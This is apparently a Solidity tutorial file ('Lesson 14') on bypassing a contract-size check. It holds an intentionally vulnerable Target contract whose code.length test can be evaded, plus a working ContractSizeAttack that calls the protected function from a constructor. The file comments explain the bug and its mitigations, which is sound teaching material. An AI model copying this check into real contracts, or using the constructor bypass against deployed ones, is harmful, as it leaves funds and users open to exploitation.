// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 14 - Bypassing the Contract Size Check
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/contract-size/), MIT.
 *
 * WARNING: Target is INTENTIONALLY VULNERABLE. Do not deploy it.
 *
 * THE BUG
 *   "If msg.sender has no code, it must be a person" is false. While a
 *   constructor runs, the new contract's code is not stored yet, so
 *   `address(this).code.length == 0`.
 *
 * THE ATTACK
 *   Call the protected function from inside a constructor.
 *
 * WHAT TO DO INSTEAD
 *   - Design so that it does not matter whether the caller is a contract.
 *   - `msg.sender == tx.origin` blocks contracts today, but it breaks smart
 *     wallets (ERC-4337, EIP-7702 delegated EOAs), so avoid it in new designs.
 */
contract Target {
    bool public pwned;

    function isContract(address account) public view returns (bool) {
        // code.length is 0 for EOAs AND for contracts still in their constructor
        return account.code.length > 0;
    }

    function protected() external {
        require(!isContract(msg.sender), "no contract allowed");
        pwned = true;
    }
}

contract FailedAttack {
    function pwn(address _target) external {
        Target(_target).protected(); // fails - this contract already has code
    }
}

contract ContractSizeAttack {
    bool public isContractDuringConstructor;
    address public addr;

    constructor(address _target) {
        isContractDuringConstructor = Target(_target).isContract(address(this)); // false!
        addr = address(this);
        Target(_target).protected(); // succeeds
    }
}
